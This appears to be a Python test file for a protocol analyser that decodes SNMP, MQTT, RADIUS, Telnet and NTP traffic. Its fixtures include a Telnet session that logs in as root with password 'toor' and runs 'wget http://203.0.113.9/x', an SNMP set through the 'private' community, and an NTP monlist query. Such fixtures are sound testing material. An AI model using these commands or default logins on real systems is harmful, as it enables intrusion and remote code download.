"""SNMP, MQTT, RADIUS, Telnet and NTP: who asks for what."""

import struct

from tests.test_readers_sql import fields, read, rows


def ber(tag, *parts):
    body = b"".join(parts)
    n = len(body)
    return bytes([tag]) + (bytes([n]) if n < 128 else b"\x82" + struct.pack("!H", n)) + body


def number(n):
    return ber(2, bytes([n]))


def oid(last, *more):
    return ber(6, bytes((0x2B, 6, 1, 2, 1, 1, last) + more))


def pdu(tag, ident, *pairs):
    return ber(tag, number(ident), number(0), number(0), ber(0x30, *(ber(0x30, a, b) for a, b in pairs)))


def v2(community, body):
    return ber(0x30, number(1), ber(4, community), body)


def v3(user, level, scoped):
    who = ber(0x30, ber(4, b"\x80\x00\x1f\x88\x01"), number(1), number(1), ber(4, user), ber(4), ber(4))
    return ber(0x30, number(3), ber(0x30, number(9), number(100), ber(4, bytes([level])), number(3)), ber(4, who), scoped)


NULL = ber(5)
SNMP = [(0, v2(b"public", pdu(0xA0, 1, (oid(1, 0), NULL), (oid(5, 0), NULL)))),
        (1, v2(b"public", pdu(0xA2, 1, (oid(1, 0), ber(4, b"Linux gw 6.1")), (oid(5, 0), ber(4, b"gw"))))),
        (0, v2(b"private", pdu(0xA3, 2, (oid(5, 0), ber(4, b"owned"))))),
        (1, v2(b"private", pdu(0xA2, 2, (oid(5, 0), ber(4, b"owned"))))),
        (0, v3(b"admin", 7, ber(4, b"\x01\x02\x03\x04")))]


def test_snmp():
    items = read("snmp", SNMP, tcp=False)
    assert rows(items) == [
        ("community public", "v2c"), ("community private", "v2c"), ("set 1.3.6.1.2.1.1.5.0 (sysName) = owned", "v2c"),
        ("user admin", "v3, authenticated, encrypted"),
        ("get 1.3.6.1.2.1.1.1.0 (sysDescr), 1.3.6.1.2.1.1.5.0 (sysName)", "v2c, 1 request")]
    assert "1.3.6.1.2.1.1.1.0 (sysDescr) = Linux gw 6.1" in fields(items[-1])["answered"]


def test_snmp_object_name_without_end():
    items = read("snmp", [(0, v2(b"c", pdu(0xA3, 1, (ber(6, b"\xff" * 5000), number(1)))))], tcp=False)
    assert items[1]["text"].startswith("set ffff")


def text(s):
    return struct.pack("!H", len(s)) + s


def packet(first, body):
    n, size = len(body), b""
    while True:
        size += bytes([n & 127 | (128 if n > 127 else 0)])
        n >>= 7
        if not n:
            return bytes([first]) + size + body


def connect(level=4, extra=b""):
    return packet(0x10, text(b"MQTT") + bytes([level, 0xC2, 0, 60]) + extra + text(b"cam7") + text(b"axel") + text(b"pw"))


PICTURE = b"\x89PNG\r\n\x1a\n" + bytes(range(256)) * 2
MQTT = [(0, connect()), (1, packet(0x20, b"\x00\x00")), (0, packet(0x82, b"\x00\x01" + text(b"cmd/#") + b"\x00" + text(b"cfg") + b"\x01")),
        (1, packet(0x30, text(b"cmd/open") + b"now")),
        (0, packet(0x32, text(b"cam/7.png") + b"\x00\x02" + PICTURE) + packet(0x30, text(b"temp") + b"21") + packet(0x30, text(b"temp") + b"22"))]


def test_mqtt():
    items = read("mqtt", MQTT)
    assert rows(items, "mqtt", "login") == [
        ("client cam7", "axel"), ("axel / pw", "MQTT 10.0.0.9"), ("topic cmd/#", "subscribed"), ("topic cfg", "subscribed"),
        ("topic cmd/open", "published by the server"), ("topic temp", "published by the client")]
    assert fields(items[-1])["first payload"] == "21" and fields(items[-1])["times"] == "2"
    picture = next(i for i in items if i["kind"] == "file")
    assert picture["data"] == PICTURE and picture["name"] == "7.png" and fields(picture)["topic"] == "cam/7.png"


def test_mqtt_5_topic_alias_and_refused_login():
    turns = [(0, connect(5, b"\x05\x11\x00\x00\x00\x0a")), (1, packet(0x20, b"\x00\x87\x00")),
             (0, packet(0x30, text(b"a/b") + b"\x03\x23\x00\x07" + b"one") + packet(0x30, text(b"") + b"\x03\x23\x00\x07" + b"two"))]
    items = read("mqtt", turns)
    assert rows(items)[1:] == [("axel / pw", "MQTT 10.0.0.9 refused"), ("topic a/b", "published by the client")]
    assert fields(items[-1])["times"] == "2"


def radius(code, ident, *pairs):
    body = b"".join(bytes([kind, len(v) + 2]) + v for kind, v in pairs)
    return struct.pack("!BBH", code, ident, 20 + len(body)) + bytes(16) + body


RADIUS = [(0, radius(1, 7, (1, b"axel"), (4, b"\x0a\x00\x00\x01"), (31, b"00-11-22-33-44-55"), (32, b"ap-3"))),
          (1, radius(3, 7, (18, b"no"))), (0, radius(1, 8, (1, b"grace"))), (1, radius(2, 8)),
          (0, radius(4, 9, (1, b"grace"), (40, b"\x00\x00\x00\x01"))), (1, radius(5, 9)), (0, radius(1, 10, (1, b"grace"))), (1, radius(3, 10))]


def test_radius():
    items = read("radius", RADIUS, tcp=False)
    assert rows(items) == [("user axel", "rejected"), ("user grace", "accepted, rejected"), ("user grace", "accounting start")]
    first = fields(items[0])
    assert (first["NAS"], first["NAS address"], first["calling station"], first["message"]) == ("ap-3", "10.0.0.1", "00-11-22-33-44-55", "no")


TELNET = [(1, b"\xff\xfd\x18gw login: "), (0, b"root\r\n"), (1, b"Password: "), (0, b"toor\r\x00"), (1, b"\r\n# "),
          (0, b"unamr\x7fe -a\r\x00"), (1, b"Linux\r\n# "), (0, b"wget http://203.0.113.9/x\r\n")]


def test_telnet():
    items = read("telnet", TELNET)
    assert rows(items)[1:] == [("root / toor", "Telnet 10.0.0.9"), ("uname -a; wget http://203.0.113.9/x", "typed by the user")]
    assert fields(items[-1])["typed"] == "uname -a\nwget http://203.0.113.9/x"


def test_telnet_shows_no_binary_as_typed():
    assert rows(read("telnet", [(0, bytes(range(128, 256)) * 4)])) == []


NTP = [(0, b"\x17\x00\x03\x2a" + bytes(4)), (1, b"\x97\x00\x03\x2a" + bytes(436)), (1, b"\x97\x01\x03\x2a" + bytes(436)),
       (0, b"\x16\x02\x00\x01" + bytes(8)), (0, b"\x23" + bytes(47))]


def test_ntp():
    assert rows(read("ntp", NTP, tcp=False)) == [
        ("monlist", "1 request, 8 B; 2 answers, 880 B"), ("control query, read variables", "1 request, 12 B; 0 answers, 0 B")]
    assert read("ntp", NTP[-1:], tcp=False) == []


TALKS = {"snmp": (False, SNMP), "mqtt": (True, MQTT), "radius": (False, RADIUS), "telnet": (True, TELNET), "ntp": (False, NTP)}
